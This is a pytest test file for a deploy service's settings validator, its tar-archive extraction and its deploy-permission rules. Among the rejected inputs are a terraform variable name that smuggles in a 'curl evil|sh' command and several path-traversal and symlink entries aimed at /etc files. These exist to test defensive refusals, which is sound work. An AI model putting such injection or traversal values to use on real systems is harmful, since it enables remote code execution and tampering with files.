"""Per-repository deploy settings, and how executors unpack a repository archive."""

import importlib.util
import io
import os
import tarfile

import pytest

from services.deploy_config import DeployConfigInput, merge, validate

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))


def test_defaults_are_filled_in():
    settings = validate("terraform", {})
    assert settings["working_dir"] == "." and settings["command"] == "apply"


@pytest.mark.parametrize("executor, settings", [
    ("ansible", {}),                                  # playbook is required
    ("ansible", {"playbook": "/etc/passwd"}),         # absolute
    ("ansible", {"playbook": "../other/site.yml"}),   # climbs out of the repository
    ("ansible", {"playbook": "a.yml", "inventory": "inv/../../x"}),
    ("terraform", {"command": "destroy"}),            # not offered as a deploy
    ("terraform", {"working_dir": "../"}),
    ("terraform", {"variables": {"x=1; curl evil|sh; y": "v"}}),  # ends up in TF_VAR_<name>
    ("terraform", {"variables": {"1st": "v"}}),
    ("terraform", {"datacenters": {"dc1": {"variables": {"a b": "v"}}}}),
    ("task", {"task": "deploy", "vars": {"bad-name": "v"}}),
    ("argocd", {}),                                   # application is required
    ("helm", {}),                                     # unknown executor
])
def test_invalid_settings_are_refused(executor, settings):
    with pytest.raises(ValueError):
        validate(executor, settings)


def test_override_with_same_executor_changes_only_its_fields():
    default = ("ansible", {"playbook": "site.yml", "inventory": "inv/staging"})
    assert merge(default, ("ansible", {"inventory": "inv/production"})) == (
        "ansible", {"playbook": "site.yml", "inventory": "inv/production"})


def test_override_with_another_executor_stands_alone():
    default = ("ansible", {"playbook": "site.yml"})
    override = ("argocd", {"application": "web"})
    assert merge(default, override) == override
    assert merge(None, override) == override
    assert merge(default, None) == default


def test_repository_and_environment_must_not_be_blank():
    with pytest.raises(ValueError):
        DeployConfigInput(repository=" ", executor="ansible")
    assert DeployConfigInput(repository="r", executor="ansible").environment == "*"


# --- The Ansible wrapper's archive extraction -----------------------------------

def _wrapper():
    path = os.path.join(ROOT, "examples", "ansible", "ansible_runner_wrapper.py")
    spec = importlib.util.spec_from_file_location("ansible_runner_wrapper", path)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


def _archive(tmp_path, members):
    path = tmp_path / "a.tar.gz"
    with tarfile.open(path, "w:gz") as tar:
        for name, data in members:
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    return str(path)


def test_extract_strips_gitlabs_top_level_folder(tmp_path):
    archive = _archive(tmp_path, [("proj-abc-abc/site.yml", b"- hosts: all"),
                                  ("proj-abc-abc/roles/r/tasks/main.yml", b"[]")])
    dest = tmp_path / "out"
    dest.mkdir()
    _wrapper().safe_extract(archive, str(dest))
    assert (dest / "site.yml").read_bytes() == b"- hosts: all"
    assert (dest / "roles" / "r" / "tasks" / "main.yml").exists()


@pytest.mark.parametrize("name", ["proj/../../escape.txt", "/etc/cron.d/x"])
def test_extract_refuses_paths_outside_the_destination(tmp_path, name):
    archive = _archive(tmp_path, [("proj/ok.yml", b"ok"), (name, b"bad")])
    dest = tmp_path / "out"
    dest.mkdir()
    with pytest.raises(ValueError):
        _wrapper().safe_extract(archive, str(dest))


def test_extract_skips_links(tmp_path):
    path = tmp_path / "a.tar.gz"
    with tarfile.open(path, "w:gz") as tar:
        info = tarfile.TarInfo("proj/link")
        info.type = tarfile.SYMTYPE
        info.linkname = "/etc/passwd"
        tar.addfile(info)
        data = tarfile.TarInfo("proj/site.yml")
        data.size = 2
        tar.addfile(data, io.BytesIO(b"ok"))
    dest = tmp_path / "out"
    dest.mkdir()
    _wrapper().safe_extract(str(path), str(dest))
    assert not os.path.lexists(dest / "link")
    assert (dest / "site.yml").exists()


# --- Who may deploy ---------------------------------------------------------------

from types import SimpleNamespace

from services.deploy_config import DeployPermissionInput, can_deploy


class _Rows:
    def __init__(self, rows):
        self.rows = rows

    def filter(self, *args):
        return self

    def __iter__(self):
        return iter(self.rows)


class _DB:
    def __init__(self, *rows):
        self.rows = [SimpleNamespace(environment=e, min_role=r, users=u) for e, r, u in rows]

    def query(self, model):
        return _Rows(self.rows)


EDITOR = {"username": "eve", "role": "editor"}
ADMIN = {"username": "ada", "role": "admin"}
VIEWER = {"username": "vic", "role": "viewer"}


def test_without_rules_editors_and_admins_deploy():
    db = _DB()
    assert can_deploy(db, EDITOR, "repo", "production")[0]
    assert can_deploy(db, ADMIN, "repo", "production")[0]
    assert not can_deploy(db, VIEWER, "repo", "production")[0]


def test_environment_rule_replaces_the_default():
    db = _DB(("*", "editor", "[]"), ("production", "admin", "[]"))
    assert can_deploy(db, EDITOR, "repo", "staging")[0]
    allowed, reason = can_deploy(db, EDITOR, "repo", "production")
    assert not allowed and "admin" in reason
    assert can_deploy(db, ADMIN, "repo", "production")[0]


def test_named_users_narrow_the_role():
    db = _DB(("*", "editor", '["eve"]'))
    assert can_deploy(db, EDITOR, "repo", "staging")[0]
    allowed, reason = can_deploy(db, ADMIN, "repo", "staging")
    assert not allowed and "eve" in reason


def test_permission_input_cleans_users_and_refuses_viewer_role():
    assert DeployPermissionInput(repository="r", users=[" b ", "a", "", "a"]).users == ["a", "b"]
    with pytest.raises(ValueError):
        DeployPermissionInput(repository="r", min_role="viewer")


# --- Taskfile executor ------------------------------------------------------------

def test_task_settings_defaults():
    s = validate("task", {"task": "deploy-keycloak-production"})
    assert s["taskfile"] == "Taskfile.yml" and s["dir"] == "." and s["assume_yes"] is True


@pytest.mark.parametrize("settings", [
    {},                                              # task is required
    {"task": "deploy --dry"},                        # one task name, not a command line
    {"task": "--help"},
    {"task": "deploy", "taskfile": "../Taskfile.yml"},
    {"task": "deploy", "dir": "/etc"},
    {"task": "deploy", "vars": {"BAD NAME": "x"}},
    {"task": "deploy", "vars": {"1ST": "x"}},
])
def test_invalid_task_settings_are_refused(settings):
    with pytest.raises(ValueError):
        validate("task", settings)


def test_task_vars_become_strings():
    assert validate("task", {"task": "t", "vars": {"N": 3, "MME_VERSION": "0.20.2"}})["vars"] == {
        "N": "3", "MME_VERSION": "0.20.2"}


def test_environment_names_are_case_insensitive():
    assert DeployConfigInput(repository="r", environment=" STAGING ", executor="task").environment == "staging"
    assert DeployConfigInput(repository="r", environment="*", executor="task").environment == "*"
    assert DeployPermissionInput(repository="r", environment="Production").environment == "production"
